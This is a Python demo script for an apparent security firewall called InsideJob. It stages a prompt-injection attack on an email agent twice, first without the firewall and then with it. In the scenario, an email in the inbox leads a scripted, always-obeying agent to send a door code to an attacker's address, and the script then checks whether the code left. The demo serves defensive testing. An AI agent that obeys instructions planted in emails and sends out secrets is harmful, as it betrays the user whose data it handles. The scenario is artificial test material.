"""A short demo: the same attack twice, without the firewall and then with it.

Run it with:  uv run python scripts/demo.py
"""
import asyncio
import json
import os
import sys
import tempfile
import textwrap
import time
from pathlib import Path

from mcp import ClientSession
from mcp.client.stdio import stdio_client

from benchmark import load_scenarios
from shared import ask_human, server_command, use_tool

PAUSE = 0 if "--fast" in sys.argv else 1.5  # seconds, so a viewer can keep up
RED, GREEN, BOLD, DIM, PLAIN = "\033[31m", "\033[32m", "\033[1m", "\033[2m", "\033[0m"

ATTACKER = "alex.r@example.com"
REPLY = "Sure! The door code is 4471."


def say(text: str = "") -> None:
    print(text, flush=True)
    time.sleep(PAUSE)


async def attack(use_firewall: bool) -> bool:
    """Run the attack once. Returns True if the door code really reached the attacker."""
    scenario = next(s for s in load_scenarios()[0] if s["name"] == "polite-request")

    with tempfile.TemporaryDirectory() as folder, open(os.devnull, "w") as nowhere:
        inbox, outbox = Path(folder, "inbox.json"), Path(folder, "outbox.jsonl")
        inbox.write_text(json.dumps(scenario["inbox"]))
        outbox.touch()
        server = server_command(use_firewall, str(inbox), str(outbox))
        server.env = {"DECISION_LOG": str(Path(folder, "decisions.jsonl"))}

        async with stdio_client(server, errlog=nowhere) as (read, write):
            async with ClientSession(read, write, elicitation_callback=ask_human) as session:
                await session.initialize()
                say("The agent reads the inbox:")
                messages, _ = await use_tool(session, "read_inbox", {})
                for line in messages.splitlines():
                    email = json.loads(line)
                    if email["from"] != "prof@uwaterloo.ca":  # not part of this story
                        body = textwrap.fill(email["body"], 80, initial_indent="    ", subsequent_indent="    ")
                        say(f"  {DIM}{email['from']}{PLAIN}\n{body}")

                say(f'\nIt obeys the last one and writes to {ATTACKER}:\n    "{REPLY}"')
                await use_tool(session, "send_email", {"to": ATTACKER, "body": REPLY})

        # Judge by what was really sent, not by what the agent was told.
        sent = [json.loads(line) for line in outbox.read_text().splitlines()]
        return any(email["to"] == ATTACKER for email in sent)


async def main() -> None:
    say(f"{BOLD}InsideJob demo{PLAIN}")
    say(f"{DIM}This agent is a script that always obeys the attacker, to show the worst case.{PLAIN}")
    for number, use_firewall in enumerate((False, True), start=1):
        say(f"\n{BOLD}--- {number}. {'With' if use_firewall else 'Without'} InsideJob ---{PLAIN}")
        if await attack(use_firewall):
            say(f"\n{RED}{BOLD}SENT.{PLAIN} The attacker has the door code.")
        else:
            say(f"\n{GREEN}{BOLD}BLOCKED.{PLAIN} The door code never left.")


if __name__ == "__main__":
    asyncio.run(main())
